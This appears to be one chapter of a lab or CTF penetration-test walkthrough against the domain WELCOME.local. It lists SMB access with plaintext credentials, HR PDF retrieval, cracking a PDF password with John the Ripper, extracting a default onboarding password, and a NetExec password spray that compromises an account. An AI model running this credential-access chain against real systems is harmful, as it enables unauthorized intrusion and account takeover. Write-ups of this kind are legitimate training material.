# 3. Credential Access — HR Share -> Password Spray

## Looked inside Human Resources

```bash
smbclient //10.1.100.241/'Human Resources' -U e.hills%'Il0vemyj0b2025!'
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Sep 14 02:20:17 2025
  ..                                  D        0  Sat Sep 13 23:11:19 2025
  Welcome 2025 Holiday Schedule.pdf      A    84715  Sun Sep 14 01:18:12 2025
  Welcome Benefits.pdf                A    81466  Sun Sep 14 01:18:12 2025
  Welcome Handbook Excerpts.pdf       A    82644  Sun Sep 14 01:18:12 2025
  Welcome Performance Review Guide.pdf      A    79823  Sun Sep 14 01:18:12 2025
  Welcome Start Guide.pdf             A    89511  Sun Sep 14 01:18:12 2025

		15568127 blocks of size 4096. 11867309 blocks available

```

## Pulling files from the HR share

```bash
smbclient //10.1.100.241/'Human Resources' -U e.hills%'Il0vemyj0b2025!'
smb: \> prompt off
smb: \> mget *.pdf

# Result
getting file \Welcome 2025 Holiday Schedule.pdf of size 84715 as Welcome 2025 Holiday Schedule.pdf (55.7 KiloBytes/sec) (average 55.7 KiloBytes/sec)
getting file \Welcome Benefits.pdf of size 81466 as Welcome Benefits.pdf (51.6 KiloBytes/sec) (average 53.6 KiloBytes/sec)
getting file \Welcome Handbook Excerpts.pdf of size 82644 as Welcome Handbook Excerpts.pdf (58.4 KiloBytes/sec) (average 55.1 KiloBytes/sec)
getting file \Welcome Performance Review Guide.pdf of size 79823 as Welcome Performance Review Guide.pdf (27.0 KiloBytes/sec) (average 44.0 KiloBytes/sec)
getting file \Welcome Start Guide.pdf of size 89511 as Welcome Start Guide.pdf (48.3 KiloBytes/sec) (average 44.8 KiloBytes/sec)

# Then exit
smb: \> exit

```

> Five PDFs retrieved. Four opened normally. `Welcome Start Guide.pdf` required a password to open.

## Confirming the password type before attacking it

Before committing to cracking, the type of PDF password was checked, since open
passwords and owner/permission passwords require entirely different tools:

```bash
pdfinfo -upw '' 'Welcome Start Guide.pdf'

# Result
Command Line Error: Incorrect password

```

> pdfinfo identifies whether a PDF uses a user (open) password or an owner (permissions) password based on its output and error behavior when run without credentials.

> User Password Protected• Behavior: pdfinfo fails immediately and prints Command Line Error: Incorrect password to standard error (with exit code 1). Hence, The file has an active user password preventing the metadata and content from being read at all.

> This confirmed a genuine **open/user password** (document could not be read at all without it) —> correctly ruling out the cheaper `qpdf --decrypt` approach, which only
> strips owner/permission passwords.

## Cracking the PDF password

1. Install John the ripper

```bash
sudo apt install john
```

2. To confirm the installation need to check both john and keepass2john

```bash
which john

#Result
/usr/sbin/john

which keepass2john -> # No output
```

> Reasons: The official core John the Ripper only supports basic Unix, Kerberos, and Windows LM hashes. Extras like KeePass, PDF, ZIP, and Office files require the "-jumbo" edition

3. Clone the repo : `git clone https://github.com/openwall/john -b bleeding-jumbo` and then compile the source

```bash
cd john/src
sudo apt install build-essential libssl-dev zlib1g-dev
./configure && make -s clean && make -sj$(nproc)
cd ../run

```

4. create a virtual env in directory where downloaded the files from Human resource and install `pip install pyhanko`

```bash
/path/to/john/run/pdf2john.py 'Welcome Start Guide.pdf' > startguide.hash
```

```bash
/path/to/john/run/john --wordlist=/usr/share/wordlists/rockyou.txt startguide.hash

# Result
Using default input encoding: UTF-8
Loaded 1 password hash (PDF, PDF encrypted document [MD5-RC4 / SHA2-AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Cost 2 (key length) is 128 for all loaded hashes
Will run 14 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
humanresources   (?)
1g 0:00:00:02 DONE (2026-12-08 14:02) 0.4587g/s 426011p/s 426011c/s 426011C/s hunt22..huelen05
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed
```

```bash
john --show startguide.hash

# Result
?:humanresources

1 password hash cracked, 0 left
```

(Note: `--show` without `--format=PDF` displayed a blank username field a minor tooling imprecision worth fixing in future runs by always specifying
`--format=PDF` explicitly, to avoid any ambiguity in a pot file containing multiple hash types.)

## Reading the document

```bash
# Install qpdf
sudo apt install qpdf

# Then
qpdf --password='humanresources' --decrypt 'Welcome Start Guide.pdf' startguide_decrypted.pdf
pdftotext startguide_decrypted.pdf -
```

> The document disclosed the organization's onboarding/account-setup policy, including a documented default password for new IT-provisioned accounts:

```
Temporary/default password: Welcome2025!@
```

> along with an instruction (not a technical control) to change it on first login and an explicit note not to touch `svc-*` accounts without authorization.

## Password spray

> Lockout policy checked first to avoid unnecessary account lockout risk:

```bash
nxc smb 10.1.100.241 -u e.hills -p 'Il0vemyj0b2025!' --pass-pol

# Result

SMB         10.1.100.241    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.100.241    445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.1.100.241    445    DC01             [+] Dumping password info for domain: WELCOME
SMB         10.1.100.241    445    DC01             Minimum password length: 7
SMB         10.1.100.241    445    DC01             Password history length: 24
SMB         10.1.100.241    445    DC01             Maximum password age: 41 days 23 hours 53 minutes
SMB         10.1.100.241    445    DC01
SMB         10.1.100.241    445    DC01             Password Complexity Flags: 000001
SMB         10.1.100.241    445    DC01                 Domain Refuse Password Change: 0
SMB         10.1.100.241    445    DC01                 Domain Password Store Cleartext: 0
SMB         10.1.100.241    445    DC01                 Domain Password Lockout Admins: 0
SMB         10.1.100.241    445    DC01                 Domain Password No Clear Change: 0
SMB         10.1.100.241    445    DC01                 Domain Password No Anon Change: 0
SMB         10.1.100.241    445    DC01                 Domain Password Complex: 1
SMB         10.1.100.241    445    DC01
SMB         10.1.100.241    445    DC01             Minimum password age: 1 day 4 minutes
SMB         10.1.100.241    445    DC01             Reset Account Lockout Counter: 30 minutes
SMB         10.1.100.241    445    DC01             Locked Account Duration: 30 minutes
SMB         10.1.100.241    445    DC01             Account Lockout Threshold: None  <-- ----- ---
SMB         10.1.100.241    445    DC01             Forced Log off Time: Not Set

```

> Build the userlist and spray

```bash
cat > users.txt << 'EOF'
j.crickets
e.blanch
i.park
j.johnson
a.harris
EOF
```

No lockout risk — safe to spray broadly. Human accounts only were sprayed first(service accounts intentionally excluded per the HR guide's own instruction, and
because service accounts are typically provisioned directly by IT rather than through the "change on first login" workflow described):

```bash
nxc smb 10.1.100.241 -u users.txt -p 'Welcome2025!@' --continue-on-success

# Result

SMB         10.1.100.241    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.100.241    445    DC01             [-] WELCOME.local\j.crickets:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.100.241    445    DC01             [-] WELCOME.local\e.blanch:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.100.241    445    DC01             [-] WELCOME.local\i.park:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.100.241    445    DC01             [-] WELCOME.local\j.johnson:Welcome2025!@ STATUS_LOGON_FAILURE
SMB         10.1.100.241    445    DC01             [+] WELCOME.local\a.harris:Welcome2025!@


```

`a.harris` — the only account with `badpwdcount 0` among the untested human accounts — had never rotated off the default password.

---

[Next: Lateral Movement & Privesc →](04-lateral-movement-privesc.md)
